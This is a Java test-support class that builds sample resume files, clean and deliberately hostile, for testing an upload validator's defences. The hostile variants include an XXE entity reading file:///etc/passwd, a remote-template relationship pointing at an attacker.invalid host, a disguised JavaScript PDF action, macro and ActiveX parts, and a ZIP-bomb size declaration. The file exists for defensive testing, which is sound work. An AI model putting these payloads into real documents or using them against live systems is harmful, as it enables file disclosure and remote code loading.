package com.handigital.talenthiring.documentservice.testsupport;

import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.UncheckedIOException;
import java.nio.charset.StandardCharsets;
import java.util.Arrays;
import java.util.Base64;
import java.util.LinkedHashMap;
import java.util.Map;
import java.util.zip.CRC32;
import java.util.zip.ZipEntry;
import java.util.zip.ZipOutputStream;

/**
 * Minimal but structurally real resume files, and deliberately hostile
 * variants, built in memory. Each clean file can carry a caller-chosen marker
 * so a test can prove the content never reaches a log. No real malware.
 */
public final class ResumeSamples {

    public static final String MAIN_CONTENT_TYPE =
            "application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml";

    private ResumeSamples() {
    }

    // ------------------------------------------------------------------- PDF

    public static byte[] pdf(String marker) {
        return ("%PDF-1.4\n1 0 obj\n<< /Type /Catalog /Marker (" + marker + ") /OpenAction 2 0 R >>\nendobj\n"
                + "trailer\n<< >>\n%%EOF\n").getBytes(StandardCharsets.US_ASCII);
    }

    /** A PDF whose catalog carries {@code name} (written exactly as given, e.g. "/J#61vaScript"). */
    public static byte[] pdfWithName(String name) {
        return ("%PDF-1.4\n1 0 obj\n<< /Type /Catalog /AA << /O << /S " + name + " >> >> >>\nendobj\n"
                + "trailer\n<< >>\n%%EOF\n").getBytes(StandardCharsets.US_ASCII);
    }

    /** "%PDF-" header but no %%EOF trailer: a truncated or fake PDF. */
    public static byte[] truncatedPdf() {
        return "%PDF-1.4\n1 0 obj\n<< >>\n".getBytes(StandardCharsets.US_ASCII);
    }

    // ------------------------------------------------------------------- DOC

    /** A legacy Word 97-2003 file (OLE2 + WordDocument stream). Refused: DOC is not accepted. */
    public static byte[] doc() {
        byte[] data = new byte[512 * 4];
        byte[] signature = {(byte) 0xD0, (byte) 0xCF, 0x11, (byte) 0xE0, (byte) 0xA1, (byte) 0xB1, 0x1A, (byte) 0xE1};
        System.arraycopy(signature, 0, data, 0, signature.length);
        byte[] stream = "WordDocument".getBytes(StandardCharsets.UTF_16LE);
        System.arraycopy(stream, 0, data, 1024, stream.length);
        return data;
    }

    // ------------------------------------------------------------------ DOCX

    public static byte[] docx() {
        return zip(docxParts(contentTypes("")));
    }

    /** A macro-enabled document (.docm) renamed to .docx: vbaProject part and macroEnabled main type. */
    public static byte[] docm() {
        Map<String, byte[]> parts = docxParts(
                "<Default Extension=\"bin\" ContentType=\"application/vnd.ms-office.vbaProject\"/>");
        parts.put("word/vbaProject.bin", new byte[]{1, 2, 3});
        return zip(parts);
    }

    /** Only the content-type declaration betrays the macros (no vbaProject part name). */
    public static byte[] docxDeclaringMacroContentType() {
        return zip(docxParts(contentTypes(
                "<Override PartName=\"/word/x.bin\" ContentType=\"application/vnd.ms-word.vbaData+xml\"/>")));
    }

    /** VBA part under an unusual case and path. */
    public static byte[] docxWithCaseVariantVbaPart() {
        Map<String, byte[]> parts = docxParts(contentTypes(""));
        parts.put("custom/VBAProject.BIN", new byte[]{1});
        return zip(parts);
    }

    public static byte[] docxWithActiveX() {
        Map<String, byte[]> parts = docxParts(contentTypes(""));
        parts.put("word/activeX/activeX1.xml", "<ax/>".getBytes(StandardCharsets.UTF_8));
        return zip(parts);
    }

    public static byte[] docxWithEmbeddedOleObject() {
        Map<String, byte[]> parts = docxParts(contentTypes(""));
        parts.put("word/embeddings/oleObject1.bin", new byte[]{1});
        return zip(parts);
    }

    /** Remote template injection: settings.xml.rels points at an external attachedTemplate. */
    public static byte[] docxWithExternalTemplate() {
        Map<String, byte[]> parts = docxParts(contentTypes(""));
        parts.put("word/_rels/settings.xml.rels", ("<?xml version=\"1.0\" encoding=\"UTF-8\"?>"
                + "<Relationships xmlns=\"http://schemas.openxmlformats.org/package/2006/relationships\">"
                + "<Relationship Id=\"rId1\" Type=\"http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate\""
                + " Target=\"https://attacker.invalid/t.dotm\" TargetMode=\"External\"/></Relationships>")
                .getBytes(StandardCharsets.UTF_8));
        return zip(parts);
    }

    /** A hyperlink is an ordinary external relationship and stays allowed. */
    public static byte[] docxWithExternalHyperlink() {
        Map<String, byte[]> parts = docxParts(contentTypes(""));
        parts.put("word/_rels/document.xml.rels", ("<?xml version=\"1.0\" encoding=\"UTF-8\"?>"
                + "<Relationships xmlns=\"http://schemas.openxmlformats.org/package/2006/relationships\">"
                + "<Relationship Id=\"rId1\" Type=\"http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink\""
                + " Target=\"https://example.invalid/profile\" TargetMode=\"External\"/></Relationships>")
                .getBytes(StandardCharsets.UTF_8));
        return zip(parts);
    }

    /** [Content_Types].xml with a DTD (XXE attempt). */
    public static byte[] docxWithDtd() {
        String xml = "<?xml version=\"1.0\"?><!DOCTYPE Types [<!ENTITY x SYSTEM \"file:///etc/passwd\">]>"
                + "<Types xmlns=\"http://schemas.openxmlformats.org/package/2006/content-types\">&x;"
                + "<Override PartName=\"/word/document.xml\" ContentType=\"" + MAIN_CONTENT_TYPE + "\"/></Types>";
        return zip(docxParts(xml));
    }

    /** Main part declared with a non-DOCX (macro-enabled) type. */
    public static byte[] docxWithWrongMainType() {
        String xml = "<?xml version=\"1.0\"?><Types xmlns=\"http://schemas.openxmlformats.org/package/2006/content-types\">"
                + "<Override PartName=\"/word/document.xml\" ContentType=\"application/vnd.ms-word.document.macroEnabled.main+xml\"/></Types>";
        return zip(docxParts(xml));
    }

    /** [Content_Types].xml inflating past the 256 KiB cap. */
    public static byte[] docxWithOversizedContentTypes() {
        return zip(docxParts(contentTypes("<!--" + "A".repeat(300 * 1024) + "-->")));
    }

    /** A ZIP that is not a Word document (e.g. an XLSX). */
    public static byte[] otherZip() {
        Map<String, byte[]> parts = new LinkedHashMap<>();
        parts.put("[Content_Types].xml", ("<?xml version=\"1.0\"?><Types xmlns=\"http://schemas.openxmlformats.org/package/2006/content-types\">"
                + "<Override PartName=\"/xl/workbook.xml\" ContentType=\"application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml\"/></Types>")
                .getBytes(StandardCharsets.UTF_8));
        parts.put("xl/workbook.xml", "<workbook/>".getBytes(StandardCharsets.UTF_8));
        return zip(parts);
    }

    /** Two entries whose names differ only by case. */
    public static byte[] docxWithCaseCollidingNames() {
        Map<String, byte[]> parts = docxParts(contentTypes(""));
        parts.put("WORD/DOCUMENT.XML", "<evil/>".getBytes(StandardCharsets.UTF_8));
        return zip(parts);
    }

    /** The central directory and the local header disagree about the main part's name. */
    public static byte[] docxWithMismatchedLocalHeader() {
        byte[] data = docx();
        int central = centralEntry(data, "word/document.xml");
        int local = (int) readU32(data, central + 42);
        data[local + 30] = 'W'; // the local header now says "Word/document.xml"; the directory still "word/..."
        return data;
    }

    /** A stored entry that claims a 100 MB size from 1 KB of data (ZIP-bomb shaped declaration). */
    public static byte[] docxWithBombDeclaration() {
        Map<String, byte[]> parts = docxParts(contentTypes(""));
        parts.put("word/media/image1.png", new byte[1024]);
        byte[] data = zip(parts);
        int central = centralEntry(data, "word/media/image1.png");
        int local = (int) readU32(data, central + 42);
        writeU32(data, central + 24, 100L * 1024 * 1024);
        writeU32(data, local + 22, 100L * 1024 * 1024);
        return data;
    }

    // -------------------------------------------------------------- others

    public static byte[] png() {
        return new byte[]{(byte) 0x89, 'P', 'N', 'G', 0x0D, 0x0A, 0x1A, 0x0A, 0, 0, 0, 0x0D};
    }

    public static byte[] windowsExecutable() {
        byte[] data = new byte[256];
        data[0] = 'M';
        data[1] = 'Z';
        return data;
    }

    public static byte[] text() {
        return "Plain text resume\nSkills: Java\n".getBytes(StandardCharsets.US_ASCII);
    }

    public static String base64(byte[] data) {
        return Base64.getEncoder().encodeToString(data);
    }

    // ------------------------------------------------------------- builders

    private static String contentTypes(String extra) {
        return "<?xml version=\"1.0\" encoding=\"UTF-8\" standalone=\"yes\"?>"
                + "<Types xmlns=\"http://schemas.openxmlformats.org/package/2006/content-types\">"
                + "<Default Extension=\"rels\" ContentType=\"application/vnd.openxmlformats-package.relationships+xml\"/>"
                + "<Default Extension=\"xml\" ContentType=\"application/xml\"/>"
                + "<Override PartName=\"/word/document.xml\" ContentType=\"" + MAIN_CONTENT_TYPE + "\"/>"
                + extra + "</Types>";
    }

    private static Map<String, byte[]> docxParts(String contentTypesXml) {
        Map<String, byte[]> parts = new LinkedHashMap<>();
        parts.put("[Content_Types].xml", contentTypesXml.getBytes(StandardCharsets.UTF_8));
        parts.put("_rels/.rels", ("<?xml version=\"1.0\" encoding=\"UTF-8\"?>"
                + "<Relationships xmlns=\"http://schemas.openxmlformats.org/package/2006/relationships\">"
                + "<Relationship Id=\"rId1\" Type=\"http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument\""
                + " Target=\"word/document.xml\"/></Relationships>").getBytes(StandardCharsets.UTF_8));
        parts.put("word/document.xml", ("<w:document xmlns:w=\"http://schemas.openxmlformats.org/wordprocessingml/2006/main\">"
                + "<w:body><w:p><w:r><w:t>Resume</w:t></w:r></w:p></w:body></w:document>").getBytes(StandardCharsets.UTF_8));
        return parts;
    }

    /** STORED entries with sizes in the local headers, so tests can patch them deterministically. */
    private static byte[] zip(Map<String, byte[]> parts) {
        try {
            ByteArrayOutputStream out = new ByteArrayOutputStream();
            try (ZipOutputStream zip = new ZipOutputStream(out)) {
                for (Map.Entry<String, byte[]> part : parts.entrySet()) {
                    ZipEntry entry = new ZipEntry(part.getKey());
                    byte[] bytes = part.getValue();
                    if (bytes.length > 64 * 1024) {
                        entry.setMethod(ZipEntry.DEFLATED);
                    } else {
                        CRC32 crc = new CRC32();
                        crc.update(bytes);
                        entry.setMethod(ZipEntry.STORED);
                        entry.setSize(bytes.length);
                        entry.setCompressedSize(bytes.length);
                        entry.setCrc(crc.getValue());
                    }
                    zip.putNextEntry(entry);
                    zip.write(bytes);
                    zip.closeEntry();
                }
            }
            return out.toByteArray();
        } catch (IOException e) {
            throw new UncheckedIOException(e);
        }
    }

    /** Offset of the central-directory record (signature PK\1\2) whose name is {@code name}. */
    private static int centralEntry(byte[] data, String name) {
        byte[] needle = name.getBytes(StandardCharsets.UTF_8);
        for (int i = 0; i + 46 + needle.length <= data.length; i++) {
            if (readU32(data, i) == 0x02014b50L && (readU32(data, i + 28) & 0xFFFF) == needle.length
                    && Arrays.equals(Arrays.copyOfRange(data, i + 46, i + 46 + needle.length), needle)) {
                return i;
            }
        }
        throw new IllegalStateException("no central directory entry for " + name);
    }

    private static long readU32(byte[] data, int at) {
        return (data[at] & 0xFFL) | ((data[at + 1] & 0xFFL) << 8)
                | ((data[at + 2] & 0xFFL) << 16) | ((data[at + 3] & 0xFFL) << 24);
    }

    private static void writeU32(byte[] data, int at, long value) {
        data[at] = (byte) value;
        data[at + 1] = (byte) (value >>> 8);
        data[at + 2] = (byte) (value >>> 16);
        data[at + 3] = (byte) (value >>> 24);
    }
}
